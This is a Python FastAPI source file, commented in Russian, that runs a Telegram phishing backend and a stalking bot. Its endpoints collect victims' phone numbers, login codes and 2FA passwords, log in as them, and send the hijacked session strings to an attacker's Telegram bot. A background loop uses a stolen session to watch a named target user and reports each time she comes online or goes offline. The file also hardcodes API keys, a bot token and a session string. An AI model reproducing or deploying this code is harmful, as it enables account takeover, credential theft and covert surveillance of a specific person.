import asyncio
import time
from datetime import datetime
from fastapi import FastAPI, Form
from fastapi.middleware.cors import CORSMiddleware
from telethon import TelegramClient, events
from telethon.sessions import StringSession
from telethon.tl.types import UserStatusOnline
import requests

app = FastAPI()
app.add_middleware(CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"])

API_ID = 37405327
API_HASH = "4d415e48b88baec3956776a563951213"
BOT_TOKEN = "8221318531:AAGJUhswG6G1HIKhZXMxgeKX5ccAVAOXnNA"
CHAT_ID = "9008389826"

# ЦЕЛЬ
TARGET_USER = "Sonya_f_14" 

# ТВОЯ СВЕЖАЯ СЕССИЯ ИЗ БОТА (11:45)
SPY_SESSION = "1ApWapzMBuyVy7IDyjvl-Irlvb6CMV8Gglj9xkhH5hp-I4ocXsozoLO_lfmpcvUHW_DQznwgXXupSxhmBpBR19j8JyIRA0s6HIXi6WRJbB-W5EAFvlyQHeTLVZoLF0QGW_fpnfdXdMqJ8hklUqrRUX6_2KLBSZBbGirwccTv1ZytU2obBmcmENchtsaGTDh5TWPCq-TnGIruzMIA7WrS72_gOjI82_S2vzViGBJOTNdmT5f25j-r7-wMhCdmLXTvBX_tWU8W0SGiRSki3XEGqpB8veyFk2eXWmVggte16KV7aWz6xxmKUfqmsr0qFENEeEE4MU58t73p250wyl9q88WNjztPE8U="

# Хранилище сессий для фишинга
sessions = {}

# --- ЛОГИКА ФИШИНГА (САЙТ) ---
@app.post("/send_code")
async def send_code(phone: str = Form(...)):
    try:
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        result = await client.send_code_request(phone)
        sessions[phone] = {"client": client, "hash": result.phone_code_hash}
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🔴 НОМЕР: {phone}"})
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_code")
async def verify_code(phone: str = Form(...), code: str = Form(...)):
    try:
        client = sessions[phone]["client"]
        try:
            await client.sign_in(phone, code, phone_code_hash=sessions[phone]["hash"])
        except Exception as e:
            if "password" in str(e).lower():
                requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🟡 НОМЕР: {phone}\n🔑 КОД: {code}\nТребуется 2FA."})
                return {"status": "2fa"}
            raise e
        session_str = client.session.save()
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🟢 УСПЕХ! {phone}\n\nСессия:\n`{session_str}`"})
        await client.disconnect()
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_pass")
async def verify_pass(phone: str = Form(...), password: str = Form(...)):
    try:
        client = sessions[phone]["client"]
        await client.sign_in(password=password)
        session_str = client.session.save()
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": f"🟢 УСПЕХ (2FA)! {phone}\n\nСессия:\n`{session_str}`"})
        await client.disconnect()
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

# --- ЛОГИКА СЛЕЖКИ (БОТ) ---
spy_client = TelegramClient(StringSession(SPY_SESSION), API_ID, API_HASH)
bot_client = TelegramClient("bot_session", API_ID, API_HASH)

@bot_client.on(events.NewMessage(pattern='/start'))
async def start_handler(event):
    await event.reply(f"🕵️‍♂️ Я работаю! Слежу за `{TARGET_USER}`.")

async def spy_loop():
    print(">>> ЗАПУСК СЛЕЖКИ...")
    await spy_client.connect()
    await bot_client.start(bot_token=BOT_TOKEN)
    print(">>> СЛЕЖКА АКТИВНА!")
    
    await bot_client.send_message(CHAT_ID, f"🕵️‍♂️ *Слежка запущена!*\nЦель: `{TARGET_USER}`")
    
    last_status = "offline"
    online_start_time = None
    
    while True:
        try:
            user = await spy_client.get_entity(TARGET_USER, use_cache=False)
            now = datetime.now()
            time_str = now.strftime("%H:%M:%S")
            current_status = "online" if isinstance(user.status, UserStatusOnline) else "offline"
                
            if current_status == "online" and last_status == "offline":
                online_start_time = now
                text = f"🟢 *ЦЕЛЬ ЗАШЛА В СЕТЬ!*\n🕒 Время: `{time_str}`"
                print(text)
                await bot_client.send_message(CHAT_ID, text)
            elif current_status == "offline" and last_status == "online":
                if online_start_time:
                    duration = now - online_start_time
                    text = f"🔴 *ЦЕЛЬ ВЫШЛА.*\n🕒 Время: `{time_str}`\n⏳ Был в сети: `{int(duration.total_seconds() // 60)} мин.`"
                else:
                    text = f"🔴 *ЦЕЛЬ ВЫШЛА.*\n🕒 Время: `{time_str}`"
                print(text)
                await bot_client.send_message(CHAT_ID, text)
            last_status = current_status
        except Exception as e:
            print(f"ОШИБКА: {e}")
        await asyncio.sleep(2)

@app.on_event("startup")
async def startup_event():
    asyncio.create_task(spy_loop())

@app.get("/")
@app.head("/")
async def read_root():
    return {"status": "All systems running"}
